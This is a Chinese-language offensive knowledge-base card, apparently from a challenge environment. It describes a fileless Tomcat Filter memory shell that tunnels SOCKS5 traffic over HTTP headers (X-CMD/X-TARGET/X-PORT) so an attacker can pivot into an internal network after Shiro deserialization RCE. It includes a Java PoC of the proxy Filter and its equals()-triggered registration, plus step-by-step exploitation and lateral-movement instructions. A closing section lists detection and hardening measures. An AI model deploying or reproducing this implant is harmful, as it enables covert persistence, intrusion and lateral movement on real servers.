---
id: web-java-component-tomcat-filter-memshell-socks5-proxy
title: Tomcat Filter 内存马承载 reGeorg 式 SOCKS5 代理：X-CMD/X-TARGET/X-PORT 头指令 + 会话绑定 SocketChannel，不出网 RCE 后完成内网穿透
type: scenario
domain: web
path: web/java/component/tomcat
technique: tomcat-filter-memshell-regeorg-socks5-http-proxy
tags:
- java
- tomcat
- memshell
- filter
- socks5
- proxy
- pivot
- regeorg
- no-file
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1004
  verified_at: '2026-11-22T03:41:34+08:00'
  notes: 已对照原文核对：MemReGeorg 的 X-CMD CONNECT/READ/FORWARD/DISCONNECT、X-TARGET/X-PORT、session 绑定 SocketChannel、equals(Object[]) 取 request/response/session 后 dynamicAddFilter 注册 /* 均与原文代码一致；无 sources/URL/作者；属挑战赛内网代理组件，未在真实目标复测，confidence medium 与原文相符。
url: /docs/web/java/component/tomcat/web-java-component-tomcat-filter-memshell-socks5-proxy/
draft: false
kb_aliases:
- 无文件 socks5 代理
- Filter 内存马代理
- MemReGeorg
- reGeorg 内存马
- 内存马内网穿透
- Tomcat 内存代理
---

## 一句话结论

在已能通过 Shiro 反序列化等入口在 Tomcat 应用内执行 Java 代码、但目标不能主动出网时，可以把 reGeorg 的 JSP 代理逻辑改写成 Filter 内存马：`doFilter` 读取 `X-CMD`（CONNECT/DISCONNECT/READ/FORWARD）、`X-TARGET`、`X-PORT` 请求头，在服务端打开 `SocketChannel` 并与 `HttpSession` 绑定，用 HTTP 请求/响应搬运任意 TCP 字节；恶意 Filter 通过特制 `equals(Object)` 在反序列化过程中被调用时完成 `StandardContext` 动态注册。这样攻击者只需能访问 Web 端口，就能获得一个无文件落地、重启即消失的 SOCKS5 风格内网代理。

## 原理

- **为什么用 Filter 内存马**：Shiro 本身就是一个 Filter，反序列化链执行代码时上下文里能拿到 request/response/session；把代理实现成 Filter 并注册到 `/*` 优先级最高处，无需向磁盘写 JSP，规避文件查杀与重启清理，同时所有请求都经过它。注册依赖 Tomcat 的 `StandardContext` 三表（`filterDefs`/`filterMaps`/`filterConfigs`）或 `ServletContext.addFilter` 等运行时 API，把 filter 实例挂到 `/*`。
- **注册触发为什么用 equals**：反序列化 gadget（如 HashMap 反序列化时的 key 比较）会调用对象的 `equals`。恶意类实现 `boolean equals(Object obj)`，把参数强转为 `Object[]{request, response, session}`，取出当前请求上下文并调用 `dynamicAddFilter(new MemReGeorg(), "reGeorg", "/*", request)`；一旦通过反序列化投递的调用链以这三元组调用 equals，Filter 就在内存中生效。这与冰蝎内存马用 `equals(pageContext)` 触发 defineClass 的思路同源。
- **SOCKS5-over-HTTP 协议**：客户端把代理控制信息放在 HTTP 头里：
  - `X-CMD: CONNECT` + `X-TARGET` + `X-PORT`：服务端 `SocketChannel.open()` 并连接目标，把 channel 存入 session；
  - `X-CMD: READ`：从 channel 读最多 512 字节写入响应体（`X-STATUS: OK`）；
  - `X-CMD: FORWARD`：读取请求 `Content-Length` 指定的 body 写入 channel；
  - `X-CMD: DISCONNECT`：关闭 socket 并 `session.invalidate()`；
  - 不是上述指令时调用 `filterChain.doFilter` 保持正常业务。
  这样 HTTP 的请求/响应就是双向数据通道，配合 reGeorg 客户端即可当成 SOCKS5 代理使用。
- **为什么适合不出网场景**：代理监听/复用 Web 端口，服务端只做「被动接收 HTTP → 向内网目标发起连接」，不要求目标主动外连攻击者；内网横向（如访问另一台机器的 AJP 8009、管理后台、数据库）的流量都由受害 Web 服务器代发。
- **前提**：攻击者已具备应用内代码执行（例如 Shiro rememberMe 反序列化、表达式注入等）；内存马在重启后消失，属于短期通道。

## 触发条件

- 已在 Tomcat Web 应用中获得 Java 代码执行能力，能触发一次反序列化或等价调用链。
- 能投递一个会使恶意对象 `equals(Object[])` 被调用的序列化结构（携带当前 request/response/session），或者具备其他动态注册 Filter 的代码执行入口。
- 目标 Tomcat 使用标准 `StandardContext` 过滤器机制（未做内核级防护/RASP 拦截反射注册）。
- 攻击者能访问 Web 端口，目标允许向所需内网地址发起出站连接。

## 利用步骤

1. 编写 `MemReGeorg implements javax.servlet.Filter`，实现上述 `X-CMD` 协议与 `dynamicAddFilter` 反射注册；同时实现 `equals(Object)`，从 `Object[]{request, response, session}` 取上下文并注册自身。
2. 把该类与触发链打包成反序列化 payload（如 TemplatesImpl/BCEL 等可加载字节码的 gadget，或容器已有的 defineClass 入口），通过 Shiro rememberMe 等入口投递，使 equals 被调用、Filter 注册成功。
3. 访问任意业务路径并带上 `X-CMD: CONNECT`、`X-TARGET`、`X-PORT` 验证：响应出现 `X-STATUS: OK` 即代理就绪；同一 JSESSIONID 维持这条 TCP 会话。
4. 配置 reGeorg 兼容客户端（或自写脚本）把 SOCKS5 请求翻译成上述四类 HTTP 指令，即可 `curl --socks5 127.0.0.1:port http://内网目标/`。
5. 利用代理访问内网 AJP 8009、管理后台、数据库等，完成横向；结束会话后发 `DISCONNECT`。
6. 排查时检查内存中的 Filter 链，重启应用可作为临时清除手段。

## PoC

```java
public class MemReGeorg implements javax.servlet.Filter {
    public void doFilter(ServletRequest rq, ServletResponse rs, FilterChain chain) throws IOException, ServletException {
        HttpServletRequest request = (HttpServletRequest) rq;
        HttpServletResponse response = (HttpServletResponse) rs;
        HttpSession session = request.getSession();
        String cmd = request.getHeader("X-CMD");
        if (cmd == null) { chain.doFilter(request, response); return; }
        response.setHeader("X-STATUS", "OK");
        if (cmd.equals("CONNECT")) {
            SocketChannel sc = SocketChannel.open();
            sc.connect(new InetSocketAddress(request.getHeader("X-TARGET"),
                                             Integer.parseInt(request.getHeader("X-PORT"))));
            sc.configureBlocking(false);
            session.setAttribute("socket", sc);
        } else if (cmd.equals("READ")) {
            SocketChannel sc = (SocketChannel) session.getAttribute("socket");
            ByteBuffer buf = ByteBuffer.allocate(512);
            int n = sc.read(buf);
            ServletOutputStream so = response.getOutputStream();
            while (n > 0) { so.write(buf.array(), 0, n); so.flush(); buf.clear(); n = sc.read(buf); }
            so.close();
        } else if (cmd.equals("FORWARD")) {
            SocketChannel sc = (SocketChannel) session.getAttribute("socket");
            int len = request.getContentLength();
            byte[] b = new byte[len];
            request.getInputStream().read(b, 0, len);
            ByteBuffer buf = ByteBuffer.wrap(b);
            while (buf.hasRemaining()) sc.write(buf);
        } else if (cmd.equals("DISCONNECT")) {
            ((SocketChannel) session.getAttribute("socket")).socket().close();
            session.invalidate();
        }
    }
    public boolean equals(Object obj) {           // 反序列化链触发注册
        Object[] ctx = (Object[]) obj;
        this.request = (HttpServletRequest) ctx[0];
        this.response = (Response) ctx[1];
        this.session = (HttpSession) ctx[2];
        dynamicAddFilter(new MemReGeorg(), "reGeorg", "/*", request);
        return true;
    }
    // dynamicAddFilter：反射取 ServletContext.context -> ApplicationContext.context
    // -> StandardContext，临时置 state=STARTING_PREP，addFilter + addMappingForUrlPatterns("/*")，
    // filterStart() 后恢复 STARTED
}
```

说明：完整类还包含 `init/destroy`、反射注册细节与异常处理；上述为行为骨架。该代码在挑战环境作为内网代理组件使用，未在真实目标复测，confidence 标 medium。

## 变体与关联

- 动态注册 Filter 的完整机制与三表模型：[[web-java-component-tomcat-dynamic-filter-memshell]]；本卡的不同点是把 Filter 用作 TCP/SOCKS5 代理通道，而非命令执行 WebShell。
- 另一类 Filter 内存马协议桥：[[web-java-framework-shiro-behinder-filter-memshell-protocol-bridge]]（冰蝎 AES 流量 + equals(pageContext) 注册 + defineClass）；本卡改用 reGeorg 的 X-CMD 头协议，面向内网穿透。
- 不出网场景下退化为 JSP + suo5 隧道：[[web-java-component-tomcat-nooutbound-echo-jsp-webshell-memshell-fallback-suo5]]；本卡不落文件。
- 与 AJP 利用卡组合：通过该代理访问内网 8009，再用 [[web-java-component-tomcat-ajp-multipart-body-upload-include-rce]] 或 Shiro AJP 绕过横向。
- 若目标无法触发 equals 注册，可改用 `ServletContext.addFilter`/`StandardContext` 反射直连三表等其他注册方式。

## 检测与防御

- **检测**：HTTP 请求出现 `X-CMD`/`X-TARGET`/`X-PORT` 等异常头，且响应带 `X-STATUS`；同一会话短时间内 CONNECT→READ/FORWARD→DISCONNECT 的固定节奏；JVM 内 `filterConfigs`/`filterMaps` 出现名称可疑（如 `reGeorg`）的 Filter；应用发起大量非业务的内网连接。
- **防护**：部署 RASP/内存马扫描（对比启动时的 Filter 链快照）；限制应用服务器出站访问，内网端口最小暴露；对反序列化入口部署 JEP 290 白名单，堵住内存马注入源头。
- **加固**：Shiro 升级并使用随机强密钥；Tomcat 关闭不必要的 AJP；对 Web 端口做异常请求头告警；重启应用可临时清除内存马，但需配合根因修复。
